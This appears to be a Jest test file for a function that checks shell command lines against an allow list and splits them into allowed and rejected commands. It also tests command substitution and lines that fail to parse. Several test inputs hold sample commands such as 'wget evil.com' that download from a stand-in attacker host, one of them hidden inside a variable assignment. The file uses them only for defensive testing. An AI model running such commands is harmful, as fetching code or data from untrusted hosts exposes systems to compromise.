import { getCommandLineState } from '../getCommandLineState.js';

describe('getCommandLineState', () => {
  describe('shape', () => {
    it.each([
      {
        title: 'single allowed command',
        commandLine: 'echo hello',
        allowList: ['echo'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['echo'], rejected: [] },
        },
      },
      {
        title: 'single rejected command',
        commandLine: 'wget evil.com',
        allowList: ['echo'],
        expected: {
          isAllowed: false,
          commands: { allowed: [], rejected: ['wget'] },
        },
      },
      {
        title: 'allowed contains matched pattern not full command',
        commandLine: 'git status --short',
        allowList: ['git status'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['git status'], rejected: [] },
        },
      },
      {
        title: 'mixed pipeline splits into allowed and rejected',
        commandLine: 'git status --short | grep foo && wget evil.com',
        allowList: ['git status', 'grep'],
        expected: {
          isAllowed: false,
          commands: { allowed: ['git status', 'grep'], rejected: ['wget'] },
        },
      },
      {
        title: 'deduplicates allowed when same pattern matches multiple times',
        commandLine: 'echo foo && echo bar',
        allowList: ['echo'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['echo'], rejected: [] },
        },
      },
      {
        title: 'deduplicates rejected when same command denied multiple times',
        commandLine: 'wget foo && wget bar',
        allowList: ['echo'],
        expected: {
          isAllowed: false,
          commands: { allowed: [], rejected: ['wget'] },
        },
      },
    ])('$title', ({ commandLine, allowList, expected }) => {
      const actual = getCommandLineState(commandLine, allowList);
      expect(actual).toEqual(expected);
    });
  });

  describe('command substitution in assignments', () => {
    it.each([
      {
        title: 'rejects a substitution in an assignment',
        commandLine: 'r="$(wget evil.com)"',
        allowList: [],
        expected: {
          isAllowed: false,
          commands: { allowed: [], rejected: ['wget'] },
        },
      },
      {
        title: 'allows a substitution in an assignment when allowed',
        commandLine: 'r="$(wget evil.com)"',
        allowList: ['wget'],
        expected: {
          isAllowed: true,
          commands: { allowed: ['wget'], rejected: [] },
        },
      },
    ])('$title', ({ commandLine, allowList, expected }) => {
      const actual = getCommandLineState(commandLine, allowList);
      expect(actual).toEqual(expected);
    });
  });
});

describe('getCommandLineState with a command line that cannot be parsed', () => {
  it.each([
    "echo 'hello",
    'for f in; do',
    'zsh -c "echo \'hello"',
    'echo "$(for f in)"',
  ])('%s', (commandLine) => {
    const actual = getCommandLineState(commandLine, ['echo', 'zsh', 'for']);
    expect(actual).toHaveProperty('isAllowed', false);
    expect(actual).toHaveProperty('parseError', true);
  });

  it('has no parseError on a valid command line', () => {
    const actual = getCommandLineState('echo hello', ['echo']);
    expect(actual).not.toHaveProperty('parseError');
  });
});
